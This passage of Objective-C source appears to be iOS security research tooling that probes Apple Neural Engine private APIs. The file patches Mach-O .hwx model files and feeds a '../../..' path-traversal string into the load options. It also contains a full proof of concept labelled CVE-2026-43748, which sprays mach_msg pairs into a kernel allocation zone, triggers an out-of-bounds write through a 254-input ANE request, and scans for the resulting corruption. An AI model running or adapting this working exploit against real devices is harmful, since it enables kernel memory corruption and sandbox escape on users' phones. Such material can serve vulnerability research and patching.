            Class c = cls_i ? CL : MD;
            const char *cn = class_getName(c);
            ml = class_copyMethodList(object_getClass(c), &mc); // class methods
            for (unsigned i = 0; i < mc; i++)
                sum_line("anehwx:   +[%s %s]", cn,
                         sel_getName(method_getName(ml[i])));
            free(ml); ml = NULL;
            ml = class_copyMethodList(c, &mc);                // instance methods
            for (unsigned i = 0; i < mc; i++)
                sum_line("anehwx:   -[%s %s]", cn,
                         sel_getName(method_getName(ml[i])));
            free(ml); ml = NULL;
        }
    }

    // 1c. enumerate ANE-ish classes across loaded frameworks (find hwx loader)
    {
        unsigned int ncls = 0;
        Class *all = objc_copyClassList(&ncls);
        int shown = 0;
        for (unsigned i = 0; i < ncls && shown < 60; i++) {
            const char *cn = class_getName(all[i]);
            if (!cn) continue;
            BOOL hit = strstr(cn,"ANE") || strstr(cn,"Espresso")
                    || strstr(cn,"NeuralEngine") || strstr(cn,"ANEC");
            if (!hit) continue;
            shown++;
            sum_line("anehwx: cls %s", cn);
        }
        free(all);
        // method names only for classes that smell like loaders
        const char *want[] = {"Espresso","ANEPlan","ANEProgram","ANEClient",
                              "ANEModel","ANEService","ANEEngine",NULL};
        all = objc_copyClassList(&ncls);
        shown = 0;
        for (unsigned i = 0; i < ncls && shown < 25; i++) {
            const char *cn = class_getName(all[i]);
            if (!cn) continue;
            int w = -1;
            for (int k = 0; want[k]; k++)
                if (strstr(cn, want[k])) { w = k; break; }
            if (w < 0) continue;
            unsigned int mc = 0; Method *ml = class_copyMethodList(all[i], &mc);
            if (!mc) { free(ml); continue; }
            shown++;
            sum_line("anehwx: -- %s (%u imethods)", cn, mc);
            for (unsigned j = 0; j < mc && j < 45; j++)
                sum_line("anehwx:    %s", sel_getName(method_getName(ml[j])));
            free(ml);
        }
        free(all);
    }

    // 2. dump magic/cpu/subtype of every system .hwx + our ane_hwx.bin
    imgdir = @"/System/Library/ImagingNetworks";
    files = [[NSFileManager defaultManager]
             contentsOfDirectoryAtPath:imgdir error:nil];
    cands = [NSMutableArray array];
    for (NSString *f in files)
        if ([f.pathExtension isEqualToString:@"hwx"]) [cands addObject:f];
    sum_line("anehwx: %lu .hwx files", (unsigned long)cands.count);
    for (NSString *f in cands) {
        NSString *p = [imgdir stringByAppendingPathComponent:f];
        sf = fopen(p.fileSystemRepresentation, "rb");
        if (!sf) continue;
        fread(mh, 4, 8, sf); fclose(sf);
        sum_line("anehwx:   %s magic=%#x cpu=%#x sub=%#x",
                 f.UTF8String, mh[0], mh[1], mh[2]);
        if ((mh[0]==0xfeedfacf || mh[0]==0xbeefface || mh[0]==0xcffaedfe)
            && !compute_hwx) { compute_hwx = p; compute_sub = mh[2]; }
    }
    bhwx = [[NSBundle mainBundle] pathForResource:@"ane_hwx" ofType:@"bin"];
    if (bhwx) {
        sf = fopen(bhwx.fileSystemRepresentation, "rb");
        if (sf) { fread(mh,4,8,sf); fclose(sf);
            sum_line("anehwx:   ane_hwx.bin magic=%#x cpu=%#x sub=%#x",
                     mh[0],mh[1],mh[2]); }
    }

    // 3. try direct file-URL loadModel on a real compute .hwx (else bundled)
    target = compute_hwx ? compute_hwx : bhwx;
    if (!target) { sum_line("anehwx: no compute hwx target"); goto out; }
    sum_line("anehwx: target=%s", target.UTF8String);
    anec = ((id(*)(id,SEL))objc_msgSend)(CL, @selector(sharedConnection));
    if (!anec) { sum_line("anehwx: no sharedConnection"); goto out; }
    murl = [NSURL fileURLWithPath:target isDirectory:NO];
    md = ((id(*)(id,SEL,id,id))objc_msgSend)(
        MD, @selector(modelAtURL:key:), murl, @"");
    sum_line("anehwx: modelAtURL(file) -> %s", md ? "ok" : "nil");
    if (md) {
        opts = @{};
        ok = ((BOOL(*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            anec, @selector(loadModel:options:qos:error:), md, opts, 2, &err);
        @try { ph = ((unsigned long long(*)(id,SEL))objc_msgSend)(
                  md, @selector(programHandle)); } @catch (...) {}
        sum_line("anehwx: loadFile ok=%d handle=%#llx err=%s",
                 ok, ph, nserr_str(err));
    }

    // 3b. is a compiled model already cached for this hwx?
    if (md) {
        @try {
            BOOL ex = ((BOOL(*)(id,SEL,id))objc_msgSend)(
                anec, @selector(compiledModelExistsFor:), md);
            sum_line("anehwx: compiledExists=%d", ex);
        } @catch (...) {}
    }
    // 3c. realtime load path (may handle raw hwx differently)
    if (md && !ph) {
        err = nil;
        ok = ((BOOL(*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            anec, @selector(loadRealTimeModel:options:qos:error:),
            md, @{}, 2, &err);
        ph = 0;
        @try { ph = ((unsigned long long(*)(id,SEL))objc_msgSend)(
                  md, @selector(programHandle)); } @catch (...) {}
        sum_line("anehwx: loadRT ok=%d handle=%#llx err=%s",
                 ok, ph, nserr_str(err));
    }

    // 4. DeviceOpen on H11ANEIn if we got a handle (safe, no request)
    if (ph) {
        svc = IOServiceGetMatchingService(
            kIOMainPortDefault, IOServiceMatching("H11ANEIn"));
        if (svc) {
            okr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
            IOObjectRelease(svc);
            if (okr == KERN_SUCCESS && conn) {
                struct { uint64_t f[2]; } din; memset(&din,0,sizeof din);
                din.f[0] = ph;
                memset(dout,0,sizeof dout); dosz = sizeof(dout);
                dkr = IOConnectCallStructMethod(conn, 0,
                    &din, sizeof(din), dout, &dosz);
                sum_line("anehwx: DeviceOpen kr=%#x outsz=%zu", dkr, dosz);
                IOServiceClose(conn);
            } else sum_line("anehwx: IOServiceOpen kr=%#x", okr);
        } else sum_line("anehwx: no H11ANEIn service");
    }
out:
#undef sum_line
}

// ===== HWX direct load: weightBufs recipe =====
// _ANEModel modelAtURL + _ANEClient loadModel with kANEFIsInMemoryModelTypeKey
// options. Patches cpusubtype (from a system H11 .hwx), __const/__fvmlib_init0/
// __INIT,__text section flags, LC_THREAD proc-op rand field, then writes a
// 0x4000-byte initInfo into __TEXT,__const (zeroed for programHandle-only).
// returns system hwx paths matching the ANE subtype; also sets *subOut
static NSArray *hwx_system_candidates(uint32_t *subOut)
{
    NSMutableArray *out = [NSMutableArray array];
    @autoreleasepool {
        NSBundle *b = [NSBundle bundleWithPath:
            @"/System/Library/PrivateFrameworks/AppleNeuralEngine.framework"];
        [b load];
        Class c = NSClassFromString(@"_ANEDeviceInfo");
        NSString *aneSub = nil;
        @try { aneSub = ((NSString *(*)(id,SEL))objc_msgSend)(
                    (id)c, @selector(aneSubType)); } @catch (...) {}
        if (!aneSub.length) { log_line("hwxload: no aneSubType\n"); return out; }
        NSString *want = aneSub.uppercaseString;
        NSString *dir = @"/System/Library/ImagingNetworks";
        NSArray *files = [[NSFileManager defaultManager]
            contentsOfDirectoryAtPath:dir error:nil];
        for (NSString *f in files) {
            if (![f.pathExtension isEqualToString:@"hwx"]) continue;
            if (![f containsString:want]) continue;
            NSString *p = [dir stringByAppendingPathComponent:f];
            FILE *fp = fopen(p.fileSystemRepresentation, "rb");
            if (!fp) continue;
            unsigned char hdr[32];
            uint32_t cs = 0;
            if (fread(hdr, 1, 32, fp) == 32) {
                uint32_t mg = *(uint32_t *)hdr;
                uint32_t ct = *(uint32_t *)(hdr + 4);
                cs = *(uint32_t *)(hdr + 8);
                log_line("hwxload: sys %s magic=%#x cpu=%#x sub=%#x\n",
                         f.UTF8String, mg, ct, cs);
            }
            fclose(fp);
            if (!*subOut) *subOut = cs;
            [out addObject:p];
        }
    }
    return out;
}

// patch + write + loadModel one hwx file; returns programHandle or 0.
// doPatch=0 -> verbatim copy (system hwx may not need weightBufs patches).
static unsigned long long hwxload_try(NSString *src, uint32_t subtype,
                                      const char *tag, int doPatch)
{
    @autoreleasepool {
        NSData *raw = [NSData dataWithContentsOfFile:src];
        if (!raw || raw.length < 0x100) {
            log_line("hwxload[%s]: no data (%@)\n", tag, src); return 0;
        }
        size_t msz = raw.length + (doPatch ? 0x10000 : 0x1000);
        uint8_t *mh = calloc(1, msz);
        memcpy(mh, raw.bytes, raw.length);
        struct mach_header *h = (struct mach_header *)mh;
        if (h->magic != 0xfeedface && h->magic != 0xbeefface) {
            log_line("hwxload[%s]: bad magic %#x\n", tag, h->magic);
            free(mh); return 0;
        }
        if (doPatch && subtype) h->cpusubtype = subtype;
        long initOff = -1;
        if (doPatch) {
        struct load_command *lc = (struct load_command *)(mh + 1);
        for (int i = 0; i < h->ncmds; i++,
             lc = (struct load_command *)((char *)lc + lc->cmdsize)) {
            if (lc->cmd == LC_SEGMENT_64) {
                struct segment_command_64 *seg = (void *)lc;
                struct section_64 *s = (void *)(seg + 1);
                for (int j = 0; j < seg->nsects; j++, s++) {
                    if (!strcmp(s->segname, "__TEXT") &&
                        !strcmp(s->sectname, "__const")) {
                        s->flags = 0x2C;
                        initOff = (long)s->offset;
                    }
                    if (!strcmp(s->segname, "__FVMLIB") &&
                        !strcmp(s->sectname, "__fvmlib_init0"))
                        s->flags = 0;
                    if (!strcmp(s->segname, "__INIT") &&
                        !strcmp(s->sectname, "__text"))
                        s->flags = 0x2a;
                }
            } else if (lc->cmd == LC_THREAD) {
                struct { uint32_t flavor; } *t = (void *)lc;
                if (t->flavor == 1)
                    *(uint64_t *)((char *)lc + 0x830 + 0x10) = arc4random();
            }
        }
        }
        if (doPatch && initOff > 0 && initOff + 0x4000 <= (long)msz)
            memset(mh + initOff, 0, 0x4000);
        size_t outsz = raw.length + (doPatch ? 0x10000 : 0x1000);

        NSString *mp = [NSTemporaryDirectory()
            stringByAppendingPathComponent:
                [NSString stringWithFormat:@"model_%s.hwx", tag]];
        int fd = open(mp.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0644);
        if (fd < 0) { free(mh); return 0; }
        ssize_t wr = write(fd, mh, outsz);
        close(fd);
        free(mh);
        log_line("hwxload[%s]: wrote %s wr=%zd initOff=%#lx\n",
                 tag, mp.UTF8String, wr, initOff);

        Class ANEModel = NSClassFromString(@"_ANEModel");
        Class ANEClient = NSClassFromString(@"_ANEClient");
        if (!ANEModel || !ANEClient) { log_line("hwxload: classes missing\n"); return 0; }
        id anec = ((id (*)(id,SEL))objc_msgSend)(
            (id)ANEClient, @selector(sharedConnection));
        if (!anec) { log_line("hwxload: no sharedConnection\n"); return 0; }

        char trav[0x2000];
        snprintf(trav, sizeof trav,
                 "../../../../../../../../../../../../../%s",
                 NSTemporaryDirectory().fileSystemRepresentation);
        NSString *model_str = NSTemporaryDirectory();
        NSString *model_str2 = [NSString stringWithUTF8String:trav];

        id md = ((id (*)(id,SEL,id,id))objc_msgSend)(
            ANEModel, @selector(modelAtURL:key:),
            [NSURL fileURLWithPath:mp], @"");
        if (!md) { log_line("hwxload[%s]: modelAtURL nil\n", tag); return 0; }

        SEL lsel = @selector(loadModel:options:qos:error:);
        NSError *err = nil;
        NSMutableDictionary *opts = [@{ @"kANEFIsInMemoryModelTypeKey": model_str }
                                     mutableCopy];
        BOOL lok1 = ((BOOL(*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            anec, lsel, md, opts, 2, &err);
        log_line("hwxload[%s]: load1 ok=%d err=%s\n",
                 tag, lok1, nserr_str(err));
        [opts setValue:@YES forKey:@"kANEFInMemoryModelIsCachedKey"];
        [opts setValue:model_str2 forKey:@"kANEFIsInMemoryModelTypeKey"];
        err = nil;
        BOOL lok2 = ((BOOL(*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            anec, lsel, md, opts, 1, &err);
        unsigned long long ph = 0;
        @try { ph = ((unsigned long long (*)(id,SEL))objc_msgSend)(
                  md, @selector(programHandle)); } @catch (...) {}
        log_line("hwxload[%s]: load2 ok=%d ph=%#llx err=%s\n",
                 tag, lok2, ph, nserr_str(err));
        return ph;
    }
}

static void hwxload_probe(void)
{
    log_line("[i] hwxload: weightBufs-recipe hwx load probe\n");
    uint32_t subtype = 0;
    NSArray *sys = hwx_system_candidates(&subtype);
    log_line("hwxload: subtype=%#x sys_candidates=%lu\n",
             subtype, (unsigned long)sys.count);

    // candidates: our hwx first, then system hwx files
    NSMutableArray *cands = [NSMutableArray array];
    NSString *res = [[NSBundle mainBundle] resourcePath];
    NSString *src = [res stringByAppendingPathComponent:@"ane_hwx.bin"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:src]) {
        NSString *docs = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/ane_hwx.bin"];
        if ([[NSFileManager defaultManager] fileExistsAtPath:docs]) src = docs;
    }
    [cands addObject:src];
    [cands addObjectsFromArray:sys];

    unsigned long long ph = 0;
    // ours first (needs patch), then system files verbatim, then patched
    for (NSUInteger i = 0; i < cands.count && !ph; i++) {
        char tag[32]; snprintf(tag, sizeof tag, "c%lu", (unsigned long)i);
        NSString *p = cands[i];
        BOOL ours = (i == 0);
        log_line("hwxload: try %s%s (%s)\n", tag, ours ? "" : " raw",
                 p.lastPathComponent.UTF8String);
        ph = hwxload_try(p, subtype, tag, ours ? 1 : 0);
        if (!ph && !ours) {
            snprintf(tag, sizeof tag, "p%lu", (unsigned long)i);
            log_line("hwxload: try %s patched (%s)\n", tag,
                     p.lastPathComponent.UTF8String);
            ph = hwxload_try(p, subtype, tag, 1);
        }
    }
    if (ph) {
        log_line("[!!!] hwxload: PROGRAM HANDLE = %#llx\n", ph);
    } else {
        log_line("hwxload: all candidates failed, no programHandle\n");
    }
}

// ===== CVE-2026-43748: ANE direct-path buffer-count OOB =====
// Verbatim port of vendor-poc ios_poc ViewController.m:
//   model/ (model.mil+options.plist+weights1.bin, 254-in/1-out)
//   -> compileModel+doLoadModel -> _ANERequest(254 IOSurfaces+1)
//   -> doEvaluateDirectWithModel -> kalloc.3072 OOB write
// Detection: mach_msg pair spray in same zone, scan victims for diffs.
#define CVE_IN_COUNT   254
#define CVE_OUT_COUNT  1
#define CVE_DRAIN      2048
#define CVE_PAIRS      2048
#define CVE_PAYLOAD    0xb80
#define CVE_IN_SURF    602112
#define CVE_OUT_SURF   0x4000
#define CVE_MODEL_KEY  "XVRC27/mach_msg_min/model.anehash"

typedef struct { mach_port_t hole, victim; } cve_pair_t;
typedef struct { mach_msg_header_t hdr; uint8_t bytes[]; } cve_msg_t;

static IOSurfaceRef cve_make_surface(size_t size, uint8_t fill)
{
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(size / 4),
        (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfaceBytesPerRow: @(size),
        (id)kIOSurfaceAllocSize: @(size)
    };
    IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!s) return NULL;
    IOSurfaceLock(s, 0, NULL);
    memset(IOSurfaceGetBaseAddress(s), fill, IOSurfaceGetAllocSize(s));
    IOSurfaceUnlock(s, 0, NULL);
    return s;
}

static void cve_fill_payload(uint8_t *p, uint32_t index, uint32_t role)
{
    for (size_t i = 0; i < CVE_PAYLOAD; i++)
        p[i] = (uint8_t)(0xa5u ^ (uint8_t)(index * 17u) ^
                         (uint8_t)(role * 0x31u) ^ (uint8_t)(i * 13u));
    uint64_t magic = role ? 0x5649435458563237ULL : 0x484f4c4558563237ULL;
    uint64_t marker = 0x4141414141414141ULL;
    uint64_t len = CVE_PAYLOAD;
    memcpy(p + 0x00, &magic, 8);
    memcpy(p + 0x08, &index, 4);
    memcpy(p + 0x0c, &role, 4);
    memcpy(p + 0x10, &len, 8);
    memcpy(p + 0x18, &marker, 8);
}

static mach_port_t cve_make_port(void)
{
    mach_port_t port = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port))
        return MACH_PORT_NULL;
    if (mach_port_insert_right(mach_task_self(), port, port,
                               MACH_MSG_TYPE_MAKE_SEND))
        return MACH_PORT_NULL;
    return port;
}

static void cve_send_msg(mach_port_t port, uint32_t index, uint32_t role)
{
    size_t sz = sizeof(cve_msg_t) + CVE_PAYLOAD;
    cve_msg_t *m = calloc(1, sz);
    if (!m) return;
    m->hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    m->hdr.msgh_size = (mach_msg_size_t)sz;
    m->hdr.msgh_remote_port = port;
    m->hdr.msgh_id = (mach_msg_id_t)(0x58560000u | ((role & 0xffu) << 8) |
                                     (index & 0xffu));
    cve_fill_payload(m->bytes, index, role);
    mach_msg(&m->hdr, MACH_SEND_MSG, (mach_msg_size_t)sz, 0,
             MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    free(m);
}

static kern_return_t cve_recv_msg(mach_port_t port, uint8_t *payload)
{
    size_t sz = sizeof(cve_msg_t) + CVE_PAYLOAD +
                sizeof(mach_msg_max_trailer_t) + 0x100;
    cve_msg_t *m = calloc(1, sz);
    if (!m) return KERN_FAILURE;
    kern_return_t kr = mach_msg(&m->hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                (mach_msg_size_t)sz, port, 1000,
                                MACH_PORT_NULL);
    if (kr == MACH_MSG_SUCCESS && payload) {
        if (m->hdr.msgh_size < sizeof(mach_msg_header_t) + CVE_PAYLOAD)
            kr = MACH_RCV_TOO_LARGE;
        else
            memcpy(payload, m->bytes, CVE_PAYLOAD);
    }
    free(m);
    return kr;
}

static void cve43748_probe(void)
{
    log_line("[i] cve43748: ANE direct-path OOB probe start\n");
    @autoreleasepool {
        void *h = dlopen("/System/Library/PrivateFrameworks/"
                         "AppleNeuralEngine.framework/AppleNeuralEngine",
                         RTLD_NOW | RTLD_GLOBAL);
        log_line("cve43748: dlopen=%p err=%s\n", h, h ? "-" : dlerror());
        Class model_cls = NSClassFromString(@"_ANEModel");
        Class client_cls = NSClassFromString(@"_ANEClient");
        Class surf_cls  = NSClassFromString(@"_ANEIOSurfaceObject");
        Class req_cls   = NSClassFromString(@"_ANERequest");
        if (!model_cls || !client_cls || !surf_cls || !req_cls) {
            log_line("cve43748: missing ANE classes m=%p c=%p s=%p r=%p\n",
                     model_cls, client_cls, surf_cls, req_cls);
            return;
        }
        // find bundled model/ dir
        NSString *mdir = [[NSBundle mainBundle]
            pathForResource:@"model" ofType:nil];
        if (!mdir)
            mdir = [[[NSBundle mainBundle] resourcePath]
                    stringByAppendingPathComponent:@"model"];
        NSFileManager *fm = [NSFileManager defaultManager];
        BOOL isdir = NO;
        if (![fm fileExistsAtPath:mdir isDirectory:&isdir] || !isdir ||
            ![fm fileExistsAtPath:[mdir stringByAppendingPathComponent:@"model.mil"]]) {
            log_line("cve43748: model dir missing: %s\n", mdir.UTF8String);
            return;
        }
        log_line("cve43748: model dir=%s\n", mdir.UTF8String);

        NSURL *murl = [NSURL fileURLWithPath:mdir isDirectory:YES];
        NSDictionary *opts = @{
            @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
            @"kANEFCompilationInitiatedByE5MLKey": @YES,
            @"kANEFCompilerOptionsFilenameKey": @"options.plist",
            @"kANEFModelType": @"kANEFModelMIL",
            @"kANEFNetPlistFilenameKey": @"model.mil",
        };
        id client = ((id (*)(id,SEL))objc_msgSend)(
            (id)client_cls, @selector(sharedConnection));
        id model = ((id (*)(id,SEL,id,id,id,id))objc_msgSend)(
            (id)model_cls,
            @selector(modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:),
            murl, murl, [NSString stringWithUTF8String:CVE_MODEL_KEY], nil);
        if (!model) { log_line("cve43748: modelAtURL nil\n"); return; }
        log_line("cve43748: model=%p\n", model);

        NSError *err = nil;
        BOOL ok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            client, @selector(compileModel:options:qos:error:),
            model, opts, 2, &err);
        log_line("cve43748: compile ok=%d err=%s\n", ok, nserr_str(err));
        if (err) { log_line("cve43748: compile err=%s\n",
                            [[err description] UTF8String]); return; }
        err = nil;
        ok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))objc_msgSend)(
            client, @selector(doLoadModel:options:qos:error:),
            model, opts, 2, &err);
        unsigned long long ph = ((unsigned long long (*)(id,SEL))objc_msgSend)(
            model, @selector(programHandle));
        log_line("cve43748: load ok=%d ph=%#llx err=%s\n",
                 ok, ph, nserr_str(err));
        if (!ph) { log_line("cve43748: no programHandle, abort\n"); return; }
        log_line("[!!!] cve43748: PROGRAM HANDLE = %#llx\n", ph);

        // build request: 254 IOSurface inputs + 1 output
        Class scls = surf_cls;
        NSMutableArray *inputs = [NSMutableArray arrayWithCapacity:CVE_IN_COUNT];
        NSMutableArray *iidx = [NSMutableArray arrayWithCapacity:CVE_IN_COUNT];
        NSMutableArray *outputs = [NSMutableArray arrayWithCapacity:CVE_OUT_COUNT];
        NSMutableArray *oidx = [NSMutableArray arrayWithCapacity:CVE_OUT_COUNT];
        int made = 0;
        for (uint32_t i = 0; i < CVE_IN_COUNT; i++) {
            IOSurfaceRef s = cve_make_surface(CVE_IN_SURF,
                                              (uint8_t)(0x41 + (i & 0xf)));
            if (!s) { log_line("cve43748: IOSurfaceCreate in %u fail\n", i); break; }
            id so = ((id (*)(id,SEL,void *))objc_msgSend)(
                (id)scls, @selector(objectWithIOSurface:),
                (__bridge void *)s);
            CFRelease(s);
            if (!so) break;
            [inputs addObject:so];
            [iidx addObject:@(i)];
            made++;
        }
        for (uint32_t i = 0; i < CVE_OUT_COUNT; i++) {
            IOSurfaceRef s = cve_make_surface(CVE_OUT_SURF, 0x61);
            if (!s) break;
            id so = ((id (*)(id,SEL,void *))objc_msgSend)(
                (id)scls, @selector(objectWithIOSurface:),
                (__bridge void *)s);
            CFRelease(s);
            if (!so) break;
            [outputs addObject:so];
            [oidx addObject:@0];
        }
        log_line("cve43748: surfaces made in=%d out=%lu\n",
                 made, (unsigned long)outputs.count);
        if (made < CVE_IN_COUNT || !outputs.count) {
            log_line("cve43748: not enough surfaces, abort\n"); return;
        }
        id req = ((id (*)(id,SEL,id,id,id,id,id))objc_msgSend)(
            (id)req_cls,
            @selector(requestWithInputs:inputIndices:outputs:outputIndices:procedureIndex:),
            inputs, iidx, outputs, oidx, @0);
        if (!req) { log_line("cve43748: request nil\n"); return; }
        BOOL val = 0;
        if ([req respondsToSelector:@selector(validate)])
            val = ((BOOL (*)(id,SEL))objc_msgSend)(req, @selector(validate));
        log_line("cve43748: request=%p validate=%d\n", req, val);

        // spray mach-msg pairs into kalloc.3072 zone
        mach_port_t *drain = calloc(CVE_DRAIN, sizeof(*drain));
        cve_pair_t *pairs = calloc(CVE_PAIRS, sizeof(*pairs));
        for (uint32_t i = 0; i < CVE_DRAIN; i++) {
            drain[i] = cve_make_port();
            cve_send_msg(drain[i], i, 2);
        }
        for (uint32_t i = 0; i < CVE_PAIRS; i++) {
            pairs[i].hole = cve_make_port();
            pairs[i].victim = cve_make_port();
            cve_send_msg(pairs[i].hole, i, 0);
            cve_send_msg(pairs[i].victim, i, 1);
        }
        for (uint32_t i = 0; i < CVE_PAIRS; i++)
            cve_recv_msg(pairs[i].hole, NULL);
        log_line("cve43748: spray done, triggering\n");

        // trigger
        err = nil;
        ok = ((BOOL (*)(id,SEL,id,id,id,unsigned,NSError**))objc_msgSend)(
            client, @selector(doEvaluateDirectWithModel:options:request:qos:error:),
            model, @{}, req, 2, &err);
        log_line("cve43748: trigger ok=%d err=%s\n", ok, nserr_str(err));

        // scan victims for OOB corruption
        uint8_t *exp = malloc(CVE_PAYLOAD), *act = malloc(CVE_PAYLOAD);
        int hits = 0;
        for (uint32_t i = 0; i < CVE_PAIRS; i++) {
            kern_return_t kr = cve_recv_msg(pairs[i].victim, act);
            if (kr != MACH_MSG_SUCCESS) continue;
            cve_fill_payload(exp, i, 1);
            size_t first = SIZE_MAX, changed = 0;
            for (size_t j = 0; j < CVE_PAYLOAD; j++) {
                if (act[j] != exp[j]) {
                    if (first == SIZE_MAX) first = j;
                    changed++;
                }
            }
            if (first != SIZE_MAX) {
                log_line("cve43748: HIT victim=%u first_diff=%#zx changed=%zu\n",
                         i, first, changed);
                hits++;
                if (hits > 8) break;
            }
        }
        log_line("cve43748: scan done hits=%d\n", hits);
        free(exp); free(act); free(drain); free(pairs);
    }
    log_line("[i] cve43748: done\n");
}

// ===== E5RT probe: load system .hwx via Espresso C API =====
// e5rt_program_library_create -> retain_program_function ->
// program_function_load_for_execution => ANE programHandle (H11 direct path)
static void e5rt_probe(void)
{
#define sum_line(...) do { char _sb[512]; snprintf(_sb, sizeof(_sb), __VA_ARGS__); log_line("%s\n", _sb); } while(0)
    void *esp = NULL;
    const char *names[] = {
        "e5rt_program_library_create",
        "e5rt_program_library_get_num_functions",
        "e5rt_program_library_get_function_names",
        "e5rt_program_library_retain_program_function",
        "e5rt_program_function_load_for_execution",
        "e5rt_program_function_get_name",
        "e5rt_program_function_get_num_extern_inputs",
        "e5rt_program_function_get_num_extern_outputs",
        "e5rt_program_library_release",
        "e5rt_program_function_release",
        NULL };
    void *sym[16]; int ns = 0;
    NSString *docdir2 = nil, *tmpp = nil, *bhw = nil, *mc = nil;
    NSData *bdat = nil; NSMutableData *pdat = nil; uint32_t *subp = NULL;
    const char *cands[16]; int nc = 0; void *lib = NULL; int32_t rc = 0;
    uint32_t nfun = 0; void *func = NULL, *execfn = NULL;
    const char *best = NULL; void *o1 = NULL, *o2 = NULL;
    void *s2[40]; int n2 = 0;
    void *op_opts = NULL, *op = NULL, *stream = NULL;
    void *inport[8], *outport[8], *inbuf[8], *outbuf[8];
    uint64_t nin = 0, nout = 0; void *dbp = NULL; uint64_t dsz = 0;
    void *lib0 = NULL;
    log_line("[i] e5rt: Espresso direct-load probe start\n");
    esp = dlopen("/System/Library/PrivateFrameworks/"
                 "Espresso.framework/Espresso", RTLD_NOW);
    if (!esp) { sum_line("e5rt: dlopen fail %s", dlerror()); goto out; }
    // runtime base of Espresso __TEXT (mach header) for offset math
    uintptr_t ebase = 0;
    for (uint32_t ii = 0; ii < _dyld_image_count(); ii++) {
        const char *in = _dyld_get_image_name(ii);
        if (in && strstr(in, "Espresso.framework/Espresso")) {
            ebase = (uintptr_t)_dyld_get_image_header(ii);
            sum_line("e5rt: Espresso image base=%#lx", (unsigned long)ebase);
            break;
        }
    }
    for (int i = 0; names[i]; i++) {
        sym[ns] = dlsym(esp, names[i]);
        sum_line("e5rt:   %-55s -> %p off=%#lx", names[i], sym[ns],
                 ebase && sym[ns] ?
                 (unsigned long)((char *)sym[ns] - (char *)ebase) : 0);
        ns++;
    }
    if (!sym[0] || !sym[4]) { sum_line("e5rt: missing core syms"); goto out; }

    // try library_create(path, &lib) on candidates:
    //  A) bundled ane_hwx.bin patched cpusubtype->0x1 (H11) in tmp
    //  B) raw bundled ane_hwx.bin
    //  C) system .hwx (likely sandbox-denied -> rc tells us)
    docdir2 = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    tmpp = [docdir2 stringByAppendingPathComponent:@"ane_tmp.hwx"];
    bhw = [[NSBundle mainBundle]
           pathForResource:@"ane_hwx" ofType:@"bin"];
    bdat = bhw ? [NSData dataWithContentsOfFile:bhw] : nil;
    pdat = bdat ? [bdat mutableCopy] : nil;
    if (pdat && pdat.length > 12) {
        subp = (uint32_t *)((uint8_t *)pdat.mutableBytes + 8);
        *subp = 0x1;   // H11 cpusubtype @ mach_header+8
        [pdat writeToFile:tmpp atomically:YES];
        sum_line("e5rt: patched ane_hwx.bin -> %s", tmpp.UTF8String);
    }
    const char *IB = "/System/Library/ImagingNetworks/";
    // E5 bundle forms - DISTINCT buffers (reuse corrupted earlier cands)
    static char cb[16][512];
    snprintf(cb[0], 512, "%spersonsemantics-preview.H11.E5.espresso.bundle", IB);
    snprintf(cb[1], 512, "%spersonsemantics-preview.H11.E5.espresso.bundle/H11.bundle", IB);
    snprintf(cb[2], 512, "%spersonsemantics-preview.H11.E5.espresso.bundle/H11.bundle/H11.e5", IB);
    snprintf(cb[3], 512, "%spersonsemantics-preview.H11.E5.espresso.bundle/H11.bundle/main/segment_0__ane/net.hwx", IB);
    snprintf(cb[4], 512, "%spersonsemantics-u8-v3.H11.E5.espresso.bundle", IB);
    snprintf(cb[5], 512, "%spersonsemantics-u8-v3.H11.E5.espresso.bundle/H11.bundle/H11.e5", IB);
    snprintf(cb[6], 512, "%ssmartcam_5_2_0.H11.E5.espresso.bundle", IB);
    snprintf(cb[7], 512, "%ssmartcam_5_2_0.H11.E5.espresso.bundle/H11.bundle/H11.e5", IB);
    nc = 8;
    for (int i = 0; i < 8; i++) cands[i] = cb[i];
    if (tmpp) { snprintf(cb[nc],512,"%s",tmpp.UTF8String); cands[nc]=cb[nc]; nc++; } // patched hwx
    if (bhw)  { snprintf(cb[nc],512,"%s",bhw.UTF8String);  cands[nc]=cb[nc]; nc++; } // raw hwx
    snprintf(cb[nc],512,"%spersonsemantics-preview.H11.E5.espresso.bundle/H11.bundle/main/segment_0__ane/net.hwx",IB);
    cands[nc]=cb[nc]; nc++;
    mc = [[NSBundle mainBundle] pathForResource:
          @"XVRC27_254in_1out_addchain" ofType:@"mlmodelc"];
    if (!mc) mc = [[NSBundle mainBundle].resourcePath
        stringByAppendingPathComponent:@"XVRC27_254in_1out_addchain.mlmodelc"];
    snprintf(cb[nc],512,"%s",mc.UTF8String); cands[nc]=cb[nc]; nc++; // mlmodelc dir
    // arg-permutation sweep on the best candidate (H11.e5)
    best = cb[0];   // .bundle directory - most likely libCreate input
    for (int ci = 0; ci < nc; ci++) {
        lib = NULL; rc = -1;
        typedef int32_t (*lc_t)(void *, const char *);
        rc = ((lc_t)sym[0])(&lib, cands[ci]);
        sum_line("e5rt: libCreate2(%s) rc=%#x lib=%p",
                 cands[ci], rc, lib);
        if (rc == 0 && lib && !lib0) lib0 = lib;
    }
    lib = lib0;
    if (!lib) {
        // try 3-arg permutations on best path
